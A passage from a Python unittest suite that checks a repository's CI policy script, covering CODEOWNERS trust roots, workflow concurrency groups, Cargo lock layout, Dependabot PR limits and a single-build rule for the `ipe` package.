        self.assertRefused(bad, "not one literal GitHub-hosted Ubuntu label")

    def test_job_services_refused(self) -> None:
        bad = _PRT_TREE.replace(
            "    runs-on: ubuntu-latest\n",
            "    runs-on: ubuntu-latest\n    services:\n      db:\n        image: postgres@sha256:" + "0" * 64 + "\n",
        )
        self.assertRefused(bad, "with a job services:")

    def test_workflow_defaults_shell_refused(self) -> None:
        bad = _PRT_TREE.replace("jobs:\n", "defaults:\n  run:\n    shell: sh\njobs:\n")
        self.assertRefused(bad, "defaults.run.shell")


class TestTrustRoots(unittest.TestCase):
    """Check 12b: `.github/CODEOWNERS` is live, self-protecting, and alone."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = os.path.join(self._tmp.name, ".github")
        self.tracked = [
            ".github/CODEOWNERS",
            ".github/ci/trust_roots.py",
            ".github/ci/verify-manifest.py",
            ".github/workflows/trust-root-diff.yml",
            "Cargo.toml",
            "src/a/Cargo.toml",
        ]

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, codeowners: str | None, tracked: list[str] | None = None) -> list[str]:
        if codeowners is not None:
            _write(os.path.join(self.root, "CODEOWNERS"), codeowners)
        errors: list[str] = []
        check_trust_roots(errors, root=self.root, tracked=self.tracked if tracked is None else tracked)
        return errors

    def assertRefused(self, codeowners: str | None, needle: str, tracked: list[str] | None = None) -> None:
        errors = self.errors(codeowners, tracked)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    _OK = "/.github/ @o\nCargo.toml @o\n"

    def test_valid_passes(self) -> None:
        self.assertEqual(self.errors(self._OK), [])

    def test_missing_codeowners_refused(self) -> None:
        self.assertRefused(None, "CODEOWNERS is missing")

    def test_unparseable_codeowners_refused(self) -> None:
        self.assertRefused(self._OK + "/x/[ab] @o\n", "CODEOWNERS refused")

    def test_dead_rule_refused(self) -> None:
        self.assertRefused(self._OK + "/deny.toml @o\n", "'/deny.toml' matches no tracked file")

    def test_unowned_machinery_refused(self) -> None:
        self.assertRefused(
            "/.github/ci/ @o\n/.github/CODEOWNERS @o\nCargo.toml @o\n",
            ".github/workflows/trust-root-diff.yml is not a trust root",
        )

    _MACHINERY_ONLY = "".join(f"/{p} @o\n" for p in verify_manifest.TRUST_ROOT_MACHINERY) + "Cargo.toml @o\n"

    def test_machinery_only_passes_when_nothing_else_is_tracked(self) -> None:
        self.assertEqual(self.errors(self._MACHINERY_ONLY), [])

    def test_unowned_github_file_refused(self) -> None:
        for p in (
            ".github/ci/shell_lex.py",
            ".github/workflows/ci.yml",
            ".github/actions/x/action.yml",
            ".github/ISSUE_TEMPLATE/bug.md",
        ):
            with self.subTest(path=p):
                self.assertRefused(
                    self._MACHINERY_ONLY, f"{p} is under .github/ but is not a trust root", [*self.tracked, p]
                )

    def test_owned_github_file_passes(self) -> None:
        self.assertEqual(self.errors(self._OK, [*self.tracked, ".github/ci/shell_lex.py"]), [])

    def test_stray_root_codeowners_refused(self) -> None:
        self.assertRefused(self._OK, "CODEOWNERS: a second CODEOWNERS file", [*self.tracked, "CODEOWNERS"])

    def test_stray_docs_codeowners_refused(self) -> None:
        self.assertRefused(self._OK, "docs/CODEOWNERS: a second", [*self.tracked, "docs/CODEOWNERS"])

    def _workflow(self, run: str) -> None:
        _write(os.path.join(self.root, "workflows", "w.yml"), f"on: push\njobs:\n  j:\n    steps:\n      - run: {run}\n")

    def test_unowned_ci_run_script_refused(self) -> None:
        self._workflow("bash editors/gate.sh")
        self.assertRefused(self._OK, "editors/gate.sh is run by CI but is not a trust root", [*self.tracked, "editors/gate.sh"])

    def test_unowned_dot_slash_ci_run_script_refused(self) -> None:
        self._workflow("./editors/gate.py --check")
        self.assertRefused(self._OK, "editors/gate.py is run by CI", [*self.tracked, "editors/gate.py"])

    def test_owned_ci_run_script_passes(self) -> None:
        self._workflow("bash editors/gate.sh")
        tracked = [*self.tracked, "editors/gate.sh"]
        self.assertEqual(self.errors(self._OK + "/editors/ @o\n", tracked), [])

    def test_longer_path_is_not_the_script(self) -> None:
        self._workflow("bash editors/gate.sh.bak/x editors/gate.shx")
        self.assertEqual(self.errors(self._OK, [*self.tracked, "editors/gate.sh"]), [])

    def test_live_codeowners_passes(self) -> None:
        errors: list[str] = []
        check_trust_roots(errors)
        self.assertEqual(errors, [])


_PUSH_WF = """\
name: w
on:
  push:
    branches: [main]
  pull_request:
concurrency:
  group: GROUP
  cancel-in-progress: true
jobs:
  j:
    runs-on: ubuntu-latest
    steps:
      - run: 'true'
"""


class TestPushConcurrency(unittest.TestCase):
    """Check 13: two pushes to one branch never share a concurrency group."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = self._tmp.name

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, content: str, name: str = "w.yml", extra: dict[str, str] | None = None) -> list[str]:
        _write(os.path.join(self.root, "workflows", name), content)
        for n, c in (extra or {}).items():
            _write(os.path.join(self.root, "workflows", n), c)
        errors: list[str] = []
        with mock.patch.dict(verify_manifest.LATEST_WINS_PUSH_GROUPS, {}, clear=True):
            check_push_concurrency(_load(self.root, errors), errors)
        return errors

    def group(self, group: str) -> list[str]:
        return self.errors(_PUSH_WF.replace("GROUP", group))

    def assertRefused(self, group: str, needle: str) -> None:
        errors = self.group(group)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_per_sha_push_group_passes(self) -> None:
        self.assertEqual(self.group("${{ github.workflow }}-${{ github.event_name == 'push' && github.sha || github.ref }}"), [])

    def test_plain_sha_and_run_id_groups_pass(self) -> None:
        self.assertEqual(self.group("w-${{ github.sha }}"), [])
        self.assertEqual(self.group("w-${{ github.run_id }}"), [])

    def test_event_name_compared_without_case(self) -> None:
        self.assertEqual(self.group("w-${{ github.event_name == 'PUSH' && github.sha || github.ref }}"), [])

    def test_no_concurrency_passes(self) -> None:
        self.assertEqual(self.errors(_PUSH_WF.replace("concurrency:\n  group: GROUP\n  cancel-in-progress: true\n", "")), [])

    def test_non_push_workflow_ignored(self) -> None:
        self.assertEqual(self.errors(_PUSH_WF.replace("  push:\n    branches: [main]\n", "").replace("GROUP", "fixed")), [])

    def test_per_ref_group_refused(self) -> None:
        self.assertRefused("${{ github.workflow }}-${{ github.ref }}", "same for two pushes")

    def test_constant_group_refused(self) -> None:
        self.assertRefused("pages", "same for two pushes")

    def test_sha_only_off_push_refused(self) -> None:
        self.assertRefused("w-${{ github.event_name == 'pull_request' && github.sha || github.ref }}", "same for two pushes")

    def test_negated_event_test_refused(self) -> None:
        self.assertRefused("w-${{ !(github.event_name == 'push') && github.sha || github.ref }}", "same for two pushes")

    def test_string_shorthand_concurrency_refused(self) -> None:
        errors = self.errors(_PUSH_WF.replace("concurrency:\n  group: GROUP\n  cancel-in-progress: true\n", "concurrency: w-${{ github.ref }}\n"))
        self.assertTrue(any("same for two pushes" in e for e in errors), errors)

    def test_job_level_group_refused(self) -> None:
        wf = _PUSH_WF.replace("GROUP", "w-${{ github.sha }}").replace(
            "    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    concurrency:\n      group: j-${{ github.ref }}\n"
        )
        errors = self.errors(wf)
        self.assertTrue(any("job 'j'" in e and "same for two pushes" in e for e in errors), errors)

    def test_unknown_context_refused(self) -> None:
        self.assertRefused("w-${{ github.event.head_commit.id }}", "cannot resolve")
        self.assertRefused("w-${{ env.X }}", "cannot resolve")
        self.assertRefused("w-${{ github.actor }}", "cannot resolve")

    def test_function_refused(self) -> None:
        self.assertRefused("${{ format('w-{0}', github.sha) }}", "does not evaluate")

    def test_mixed_type_comparison_refused(self) -> None:
        self.assertRefused("w-${{ github.sha == true && github.sha || github.ref }}", "different types")

    def test_number_literal_refused(self) -> None:
        self.assertRefused("w-${{ github.sha == 1 && github.sha || github.ref }}", "number literal")

    def test_unparseable_group_refused(self) -> None:
        self.assertRefused("w-${{ github.sha", "cannot prove")

    def test_non_string_group_refused(self) -> None:
        errors = self.errors(_PUSH_WF.replace("group: GROUP", "group: [a]"))
        self.assertTrue(any("no string `group`" in e for e in errors), errors)

    def test_unreadable_triggers_refused(self) -> None:
        errors = self.errors(_PUSH_WF.replace("on:\n  push:\n    branches: [main]\n  pull_request:\n", "on: 3\n"))
        self.assertTrue(any("cannot tell whether it runs on push" in e for e in errors), errors)

    def test_latest_wins_entry_exempts_and_must_exist(self) -> None:
        _write(os.path.join(self.root, "workflows", "w.yml"), _PUSH_WF.replace("GROUP", "pages"))
        errors: list[str] = []
        with mock.patch.dict(verify_manifest.LATEST_WINS_PUSH_GROUPS, {"w.yml": "r", "gone.yml": "r"}, clear=True):
            check_push_concurrency(_load(self.root, errors), errors)
        self.assertEqual(len(errors), 1, errors)
        self.assertIn("gone.yml", errors[0])

    def test_live_workflows_pass(self) -> None:
        errors: list[str] = []
        check_push_concurrency(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])

    def test_every_live_exemption_carries_a_reason(self) -> None:
        for name, why in verify_manifest.LATEST_WINS_PUSH_GROUPS.items():
            self.assertTrue(why.strip(), name)


_MERGE_GROUP_WF = """\
name: w
on:
  pull_request:
  merge_group:
concurrency:
  group: GROUP
  cancel-in-progress: CANCEL
jobs:
  j:
    runs-on: ubuntu-latest
    steps:
      - run: echo hi
"""


class TestMergeGroupConcurrency(unittest.TestCase):
    """Check 13: merge-group runs never serialize the queue nor stall behind a stale run."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = self._tmp.name

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, content: str) -> list[str]:
        _write(os.path.join(self.root, "workflows", "w.yml"), content)
        errors: list[str] = []
        with mock.patch.dict(verify_manifest.LATEST_WINS_PUSH_GROUPS, {}, clear=True):
            check_push_concurrency(_load(self.root, errors), errors)
        return errors

    def site(self, group: str, cancel: str) -> list[str]:
        return self.errors(_MERGE_GROUP_WF.replace("GROUP", group).replace("CANCEL", cancel))

    def assertRefused(self, errors: list[str], needle: str) -> None:
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_ref_keyed_group_without_merge_group_cancel_refused(self) -> None:
        errors = self.site(
            "${{ github.workflow }}-${{ github.event_name == 'push' && github.sha || github.ref }}",
            "${{ github.event_name == 'pull_request' }}",
        )
        self.assertRefused(errors, "waits behind the stale one")

    def test_constant_group_refused(self) -> None:
        self.assertRefused(self.site("queue", "true"), "runs one entry at a time")

    def test_head_ref_group_refused(self) -> None:
        self.assertRefused(self.site("w-${{ github.head_ref }}", "true"), "cannot resolve for a merge_group run")
        self.assertRefused(self.site("w-${{ github.base_ref }}", "true"), "cannot resolve for a merge_group run")

    def test_job_level_site_without_cancel_refused(self) -> None:
        wf = (
            _MERGE_GROUP_WF.replace("GROUP", "w-${{ github.ref }}")
            .replace("CANCEL", "true")
            .replace("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    concurrency:\n      group: j-${{ github.ref }}\n")
        )
        errors = self.errors(wf)
        self.assertEqual(len(errors), 1, errors)
        self.assertIn("job 'j'", errors[0])
        self.assertIn("waits behind the stale one", errors[0])

    def test_absent_cancel_counts_as_false(self) -> None:
        wf = _MERGE_GROUP_WF.replace("  cancel-in-progress: CANCEL\n", "").replace("GROUP", "w-${{ github.ref }}")
        self.assertRefused(self.errors(wf), "waits behind the stale one")

    def test_cancel_not_one_expression_refused(self) -> None:
        self.assertRefused(self.site("w-${{ github.ref }}", "'true'"), "is not exactly one")
        self.assertRefused(self.site("w-${{ github.ref }}", "x-${{ true }}"), "is not exactly one")
        self.assertRefused(self.site("w-${{ github.ref }}", "[a]"), "neither a boolean nor an expression")
        self.assertRefused(self.site("w-${{ github.ref }}", "${{ github.actor == 'x' }}"), "cannot resolve")

    def test_sha_keyed_group_without_cancel_passes(self) -> None:
        self.assertEqual(self.site("w-${{ github.sha }}", "false"), [])

    def test_ref_keyed_group_with_merge_group_cancel_passes(self) -> None:
        cancel = "${{ github.event_name == 'pull_request' || github.event_name == 'merge_group' }}"
        self.assertEqual(self.site("${{ github.workflow }}-${{ github.ref }}", cancel), [])
        self.assertEqual(self.site("w-${{ github.ref }}", "true"), [])

    def test_workflow_without_merge_group_ignored(self) -> None:
        wf = _MERGE_GROUP_WF.replace("  merge_group:\n", "").replace("GROUP", "queue").replace("CANCEL", "false")
        self.assertEqual(self.errors(wf), [])


def _lock(*packages: tuple[str, str | None]) -> str:
    out = ["# This file is automatically @generated by Cargo.", "version = 4", ""]
    for name, source in packages:
        out += ["[[package]]", f'name = "{name}"', 'version = "1.0.0"']
        if source is not None:
            out.append(f'source = "{source}"')
        out.append("")
    return "\n".join(out)


_REG = "registry+https://github.com/rust-lang/crates.io-index"
_ROOT_LOCK = _lock(("ipe", None), ("panic-scan", None), ("syn", _REG))
_DEPENDABOT = """\
version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    schedule: {interval: weekly}
  - package-ecosystem: cargo
    %s
    schedule: {interval: weekly}
"""


class TestOneLockPerGraph(unittest.TestCase):
    """Check 14: each dependency graph has one lock, and Dependabot updates it."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.repo = self._tmpdir.name
        self.root = os.path.join(self.repo, ".github")
        self.files: dict[str, str] = {"Cargo.lock": _ROOT_LOCK}
        self.dependabot = _DEPENDABOT % "directory: /"

    def tearDown(self) -> None:
        self._tmpdir.cleanup()

    def run_check(self) -> list[str]:
        for rel, text in self.files.items():
            _write(os.path.join(self.repo, rel), text)
        if self.dependabot is not None:
            _write(os.path.join(self.root, "dependabot.yml"), self.dependabot)
        errors: list[str] = []
        check_one_lock_per_graph(errors, root=self.root, tracked=sorted(self.files))
        return errors

    def assertRefused(self, needle: str) -> None:
        errors = self.run_check()
        self.assertTrue(any(needle in e for e in errors), errors)

    def test_single_root_lock_passes(self) -> None:
        self.assertEqual(self.run_check(), [])

    def test_disjoint_nested_lock_passes(self) -> None:
        self.files["editors/ext/Cargo.lock"] = _lock(("ext", None), ("syn", _REG))
        self.dependabot = _DEPENDABOT % "directories: [/, /editors/ext]"
        self.assertEqual(self.run_check(), [])

    def test_nested_lock_sharing_a_path_package_is_refused(self) -> None:
        self.files["tools/panic-scan/Cargo.lock"] = _lock(("panic-scan", None), ("syn", _REG))
        self.assertRefused("tools/panic-scan/Cargo.lock resolves panic-scan")

    def test_dependabot_on_a_shared_lock_is_refused(self) -> None:
        self.files["tools/panic-scan/Cargo.lock"] = _lock(("panic-scan", None), ("syn", _REG))
        self.dependabot = _DEPENDABOT % "directories: [/, /tools/panic-scan]"
        self.assertRefused("a second lock over the root workspace graph")

    def test_dependabot_directory_without_a_lock_is_refused(self) -> None:
        self.dependabot = _DEPENDABOT % "directories: [/, /tools/panic-scan]"
        self.assertRefused("'/tools/panic-scan' holds no tracked Cargo.lock")

    def test_dependabot_glob_directory_is_refused(self) -> None:
        self.dependabot = _DEPENDABOT % "directories: [/, /tools/*]"
        self.assertRefused("is not a literal absolute path")

    def test_dependabot_relative_directory_is_refused(self) -> None:
        self.dependabot = _DEPENDABOT % "directories: [/, tools/x]"
        self.assertRefused("is not a literal absolute path")

    def test_dependabot_without_the_root_is_refused(self) -> None:
        self.files["editors/ext/Cargo.lock"] = _lock(("ext", None))
        self.dependabot = _DEPENDABOT % "directory: /editors/ext"
        self.assertRefused("proposes no cargo update for the root Cargo.lock")

    def test_dependabot_without_cargo_is_refused(self) -> None:
        self.dependabot = "version: 2\nupdates:\n  - package-ecosystem: github-actions\n    directory: /\n"
        self.assertRefused("proposes no cargo update for the root Cargo.lock")

    def test_dependabot_both_directory_forms_is_refused(self) -> None:
        self.dependabot = _DEPENDABOT % "directory: /\n    directories: [/]"
        self.assertRefused("needs exactly one of")

    def test_missing_dependabot_is_refused(self) -> None:
        self.dependabot = None
        self.assertRefused("dependabot.yml is missing")

    def test_untracked_root_lock_is_refused(self) -> None:
        del self.files["Cargo.lock"]
        self.assertRefused("the root Cargo.lock is not tracked")

    def test_unparseable_lock_is_refused(self) -> None:
        self.files["tools/x/Cargo.lock"] = "not a lock\n"
        self.assertRefused("tools/x/Cargo.lock: declares no [[package]]; refused")

    def test_package_without_a_name_is_refused(self) -> None:
        self.files["tools/x/Cargo.lock"] = "[[package]]\nversion = \"1\"\n"
        self.assertRefused("has no single name/source")

    def test_the_pre_fix_panic_scan_layout_is_refused(self) -> None:
        # The layout that let a tool-lock-only update drift the root lock.
        self.files["tools/panic-scan/Cargo.lock"] = _lock(
            ("panic-scan", None), ("proc-macro2", _REG), ("syn", _REG)
        )
        self.dependabot = _DEPENDABOT % "directories:\n      - /\n      - /tools/panic-scan"
        errors = self.run_check()
        self.assertTrue(any("resolves panic-scan" in e for e in errors), errors)
        self.assertTrue(any("second lock over the root workspace graph" in e for e in errors), errors)

    def test_live_repository_is_clean(self) -> None:
        errors: list[str] = []
        check_one_lock_per_graph(errors)
        self.assertEqual(errors, [])



_BUDGET = """\
version: 2
updates:
  - package-ecosystem: github-actions
    directory: /
    schedule: {interval: weekly}
    %s
  - package-ecosystem: cargo
    %s
    schedule: {interval: weekly}
    %s
"""


class TestDependabotPrBudget(unittest.TestCase):
    """Check 18: every ecosystem declares a positive limit within the budget."""

    def run_check(self, actions: str, cargo: str, cargo_dir: str = "directory: /") -> list[str]:
        with tempfile.TemporaryDirectory() as root:
            _write(os.path.join(root, "dependabot.yml"), _BUDGET % (actions, cargo_dir, cargo))
            errors: list[str] = []
            check_dependabot_pr_budget(errors, root=root)
            return errors

    def assertRefused(self, needle: str, *args: str) -> None:
        errors = self.run_check(*args)
        self.assertTrue(any(needle in e for e in errors), errors)

    def test_limits_within_the_budget_pass(self) -> None:
        self.assertEqual(self.run_check("open-pull-requests-limit: 1", "open-pull-requests-limit: 2"), [])

    def test_absent_limit_is_refused(self) -> None:
        self.assertRefused("updates[0] (github-actions) needs an integer", "", "open-pull-requests-limit: 2")

    def test_zero_limit_is_refused(self) -> None:
        self.assertRefused("updates[1] (cargo) needs an integer", "open-pull-requests-limit: 1", "open-pull-requests-limit: 0")

    def test_non_integer_limits_are_refused(self) -> None:
        for bad in ("true", '"2"', "1.5", "null"):
            with self.subTest(bad=bad):
                self.assertRefused("needs an integer", "open-pull-requests-limit: 1", f"open-pull-requests-limit: {bad}")

    def test_limits_over_the_budget_are_refused(self) -> None:
        # The pre-throttle configuration: 3 + 3.
        self.assertRefused("allows 6 open update PRs", "open-pull-requests-limit: 3", "open-pull-requests-limit: 3")

    def test_one_past_the_budget_is_refused(self) -> None:
        self.assertRefused("allows 4 open update PRs", "open-pull-requests-limit: 2", "open-pull-requests-limit: 2")

    def test_each_directory_counts_against_the_budget(self) -> None:
        self.assertRefused(
            "allows 5 open update PRs", "open-pull-requests-limit: 1",
            "open-pull-requests-limit: 2", "directories: [/, /tools/x]",
        )

    def test_missing_file_is_refused(self) -> None:
        with tempfile.TemporaryDirectory() as root:
            errors: list[str] = []
            check_dependabot_pr_budget(errors, root=root)
            self.assertTrue(any("check 18" in e for e in errors), errors)

    def test_non_mapping_entry_is_refused(self) -> None:
        with tempfile.TemporaryDirectory() as root:
            _write(os.path.join(root, "dependabot.yml"), "version: 2\nupdates: [x]\n")
            errors: list[str] = []
            check_dependabot_pr_budget(errors, root=root)
            self.assertTrue(any("updates[0] (None) needs an integer" in e for e in errors), errors)

    def test_live_repository_is_clean(self) -> None:
        errors: list[str] = []
        check_dependabot_pr_budget(errors)
        self.assertEqual(errors, [])


_IB_OK = """\
on: pull_request
jobs:
  changes:
    runs-on: ubuntu-latest
    steps:
      - run: echo classify
  build-tools:
    runs-on: ubuntu-latest
    steps:
      - run: |
          cargo build --release -p ipe
          cargo build --release -p regen-cli-transcripts
      - uses: actions/upload-artifact@0000000000000000000000000000000000000000
        with:
          name: ci-ipe-release
          path: target/release/ipe
  consumer:
    needs: [changes, build-tools]
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@0000000000000000000000000000000000000000
        with:
          name: ci-ipe-release
          path: /tmp/ipe-release
      - run: |
          cd "$EMITTED"
          cargo build --release
          cargo build -p ipe-runtime-rust --target wasm32-unknown-unknown
          cargo nextest run -p ipe
"""
_IB_CONSUMER_RUN = "          cargo nextest run -p ipe\n"


_IB_FILES = {
    "Cargo.toml": '[workspace]\nmembers = ["src/ipe-cli", "src/ipe-docs", "tools/panic-scan"]\n',
    "src/ipe-cli/Cargo.toml": '[package]\nname = "ipe"\n',
    "src/ipe-cli/src/main.rs": "fn main() {}\n",
    "src/ipe-docs/Cargo.toml": '[package]\nname = "ipe_docs"\n',
    "tools/panic-scan/Cargo.toml": '[package]\nname = "panic-scan"\n',
    "editors/grammar/README.md": "x\n",
}


class TestOneIpeBuild(unittest.TestCase):
    """Check 15: ci.yml compiles `ipe` in one job; its consumers need it."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.repo = self._tmp.name
        self.root = os.path.join(self.repo, ".github")
        self.files = dict(_IB_FILES)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(self, content: str) -> list[str]:
        for rel, text in self.files.items():
            _write(os.path.join(self.repo, rel), text)
        _write(os.path.join(self.root, "workflows", "ci.yml"), content)
        errors: list[str] = []
        check_one_ipe_build(_load(self.root, errors), errors, tracked=sorted(self.files))
        return errors

    def with_consumer_step(self, run: str, extra: str = "") -> str:
        """`_IB_OK` with one more consumer step running `run` from the root."""
        step = "      - " + extra + ("\n        " if extra else "") + "run: " + run + "\n"
        return _IB_OK.replace(_IB_CONSUMER_RUN, _IB_CONSUMER_RUN + step)

    def assertRefused(self, content: str, needle: str) -> None:
        errors = self.errors(content)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def with_consumer_line(self, line: str) -> str:
        return _IB_OK.replace(_IB_CONSUMER_RUN, _IB_CONSUMER_RUN + "          " + line + "\n")

    def test_valid_workflow_passes(self) -> None:
        self.assertEqual(self.errors(_IB_OK), [])

    def test_repo_ci_yml_passes(self) -> None:
        errors: list[str] = []
        check_one_ipe_build(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual(errors, [])

    def test_second_ipe_build_refused_in_every_spelling(self) -> None:
        for line in (
            "cargo build --release -p ipe",
            "cargo b -p ipe",
            "cargo +1.98.1 --locked build --package ipe",
            "cargo --config x=1 build --package=ipe",
            "cargo build -pipe",
            "cargo build -p=ipe@0.2.5",
            "cargo run -p ipe -- check x",
            "cargo r --release -p ipe",
            "cargo rustc -p ipe",
            "cargo build --workspace",
            "cargo build --all --release",
            "cargo build --manifest-path src/ipe-cli/Cargo.toml",
            "cargo build --manifest-path=./src/ipe-cli/Cargo.toml",
            "cargo build --workspace --manifest-path $X/Cargo.toml",
            "cargo install --path src/ipe-cli",
            "cargo install ipe",
            "RUSTFLAGS=x cargo build -p ipe",
            "sh -c 'cargo build -p ipe'",
            'c""argo build -p "ipe"',
            "cargo build -p x; cargo build -p ipe",
        ):
            with self.subTest(line=line):
                self.assertRefused(self.with_consumer_line(line), "compiles `ipe`")

    def test_second_ipe_build_in_a_heredoc_refused(self) -> None:
        line = "bash <<'EOF'\n          cargo build -p ipe\n          EOF"
        self.assertRefused(self.with_consumer_line(line), "compiles `ipe`")

    def test_unreadable_package_pattern_refused(self) -> None:
        self.assertRefused(self.with_consumer_line("cargo build -p 'ip*'"), "cannot resolve")

    def test_ipe_build_by_directory_or_bin_refused(self) -> None:
        for run in (
            "cargo build",
            "cargo build --release --locked",
            "cargo -C src/ipe-cli build",
            "cargo -C src build --manifest-path ipe-cli/Cargo.toml",
            "cargo build --manifest-path Cargo.toml",
            "cargo build --manifest-path ./Cargo.toml --release",
            "cargo build --bin ipe",
            "cargo run --bin ipe -- check x",
            "cd src/ipe-cli && cargo build",
            "cd src/ipe-cli/src; cargo build",
            "(cd src/ipe-docs); cargo build",
            "pushd src/ipe-cli; cargo rustc",
            "cd src && cargo build --manifest-path ipe-cli/Cargo.toml",
            'cargo build --manifest-path "$GITHUB_WORKSPACE/src/ipe-cli/Cargo.toml"',
            "cargo build --manifest-path ${{ github.workspace }}/Cargo.toml",
            "env -u X timeout 30m cargo build",
            "bash -c 'cd src/ipe-cli && cargo build'",
            "x=$(cargo build -p ipe)",
        ):
            with self.subTest(run=run):
                self.assertRefused(self.with_consumer_step(repr(run) if ":" in run else run), "compiles `ipe`")

    def test_ipe_build_through_working_directory_refused(self) -> None:
        self.assertRefused(self.with_consumer_step("cargo build", "working-directory: src/ipe-cli"), "compiles `ipe`")
        job_default = self.with_consumer_step("cargo build").replace(
            "  consumer:\n", "  consumer:\n    defaults:\n      run:\n        working-directory: src/ipe-cli\n"
        )
        self.assertRefused(job_default, "compiles `ipe`")
        wf_default = "defaults:\n  run:\n    working-directory: src/ipe-cli\n" + self.with_consumer_step("cargo build")
        self.assertRefused(wf_default, "compiles `ipe`")

    def test_ipe_build_in_a_local_action_refused(self) -> None:
        self.files[".github/actions/b/action.yml"] = (
            "runs:\n  using: composite\n  steps:\n    - shell: bash\n      run: cargo build -p ipe\n"
        )
        self.assertRefused(self.with_consumer_step("true", "uses: ./.github/actions/b"), "compiles `ipe`")
        del self.files[".github/actions/b/action.yml"]
        self.files[".github/actions/b/action.yaml"] = (
            "runs:\n  using: composite\n  steps:\n    - uses: ./.github/actions/c\n"
        )
        self.files[".github/actions/c/action.yml"] = (
            "runs:\n  using: composite\n  steps:\n    - shell: bash\n      working-directory: src/ipe-cli\n      run: cargo build\n"
        )
        self.assertRefused(self.with_consumer_step("true", "uses: ./.github/actions/b"), "compiles `ipe`")

    def test_missing_local_action_refused(self) -> None:
        self.assertRefused(self.with_consumer_step("true", "uses: ./.github/actions/none"), "has no single action.yml")

    def test_unreadable_cargo_command_refused(self) -> None:
        for run, needle in (
            ("cargo build --frobnicate -p x", "is not one this check reads"),
            ("cargo --unknown-global build -p x", "is not one this check reads"),
            ("cargo bld -p x", "a cargo alias could compile anything"),
            ("cargo build -p", "lacks its value"),
            ("cargo build extra-operand", "is not one `cargo build` takes"),
            ("xargs cargo build", "cannot read"),
            ("env -C src/ipe-cli cargo build", "does not read"),
            ("cargo build --manifest-path src/ipe-docs", "names no Cargo.toml"),
        ):
            with self.subTest(run=run):
                self.assertRefused(self.with_consumer_step(run), needle)

    def test_bare_build_in_an_output_directory_passes(self) -> None:
        # `**/out` reserves `out/rust/Cargo.toml` for an emitted crate: the
        # manifest cargo finds there is generated, not the workspace root's.
        self.files[".gitignore"] = "**/out\n"
        for rel, text in self.files.items():
            _write(os.path.join(self.repo, rel), text)
        subprocess.run(["git", "init", "-q", self.repo], check=True)
        self.assertEqual(self.errors(self.with_consumer_step("cd editors/grammar/out/rust && cargo build --release")), [])
        # A directory the ignore rules do not reserve is searched upward.
        self.assertRefused(self.with_consumer_step("mkdir -p x && cd x && cargo build"), "compiles `ipe`")

    def test_other_packages_pass(self) -> None:
        for line in (
            "cargo build -p ipe_docs --bin gen-stdlib-docs",
            "cargo build -p ipe-runtime-rust",
            "cargo build --manifest-path tools/panic-scan/Cargo.toml",
            "cargo build --manifest-path Cargo.toml -p ipe_lsp_server",
            "cargo test -p ipe",
            "echo cargo is not run here",
        ):
            with self.subTest(line=line):
                self.assertEqual(self.errors(self.with_consumer_line(line)), [])
        for run in (
            "cargo install tree-sitter-cli --version ^0.27.0 --locked",
            "cd src/ipe-docs && cargo build",
            "cargo -C tools/panic-scan build --release",
            "cd src/ipe-cli; cargo test; cargo fmt --all -- --check",
            'cd "$dir" && cargo build',
            "(cd src/ipe-cli && cargo check)",
            "cargo build -p ipe_docs --bin gen-stdlib-docs",
            'printf "cargo build\\n"',
            "command -v cargo",
        ):
            with self.subTest(run=run):
                self.assertEqual(self.errors(self.with_consumer_step(repr(run) if ":" in run else run)), [])

    def test_consumer_without_needs_producer_refused(self) -> None:
        bad = _IB_OK.replace("needs: [changes, build-tools]", "needs: [changes]")
        self.assertRefused(bad, "without `needs: build-tools`")

    def test_consumer_with_unnamed_download_refused(self) -> None:
        bad = _IB_OK.replace("needs: [changes, build-tools]", "needs: [changes]").replace(
            "          name: ci-ipe-release\n          path: /tmp/ipe-release\n",
            "          pattern: ci-*\n",
        )
        self.assertRefused(bad, "'<unnamed>'")

    def test_producer_missing_refused(self) -> None:
        bad = _IB_OK.replace("  build-tools:\n", "  tools:\n").replace("build-tools]", "tools]")
        self.assertRefused(bad, "producer 'build-tools' is not a job")

    def test_producer_not_building_ipe_refused(self) -> None:
        bad = _IB_OK.replace("          cargo build --release -p ipe\n", "", 1)
        self.assertRefused(bad, "does not build the `ipe` package")

    def test_producer_not_uploading_refused(self) -> None:
        bad = _IB_OK.replace("name: ci-ipe-release\n          path: target", "name: other\n          path: target")
        self.assertRefused(bad, "does not upload 'ci-ipe-release'")

    def test_unreadable_workflow_refused(self) -> None:
        self.assertRefused("jobs: [1]\n", "[JOBS_NOT_MAPPING]")
        self.assertRefused("jobs: [1]\n", "check 15: ci.yml is not a loaded workflow")



_SC_LOCK = """\
version = 4

[[package]]
name = "rt"
version = "0.1.0"
dependencies = [
 "dx",
 "serde 1.0.0",
]

[[package]]
name = "dx"
version = "0.1.0"

[[package]]
name = "serde"
version = "1.0.0"
source = "registry+https://github.com/rust-lang/crates.io-index"
"""
_SC_FILES = {
    "Cargo.toml": '[workspace]\nmembers = ["src/rt", "src/dx", "src/other"]\n',
    "Cargo.lock": _SC_LOCK,
    "src/rt/Cargo.toml": '[package]\nname = "rt"\n',
    "src/rt/src/lib.rs": 'const F: &str = include_str!("../../shared/f.txt");\nconst R: &str = "../..";\n',
    "src/dx/Cargo.toml": '[package]\nname = "dx"\n',
    "src/dx/src/lib.rs": "pub fn f() {}\n",
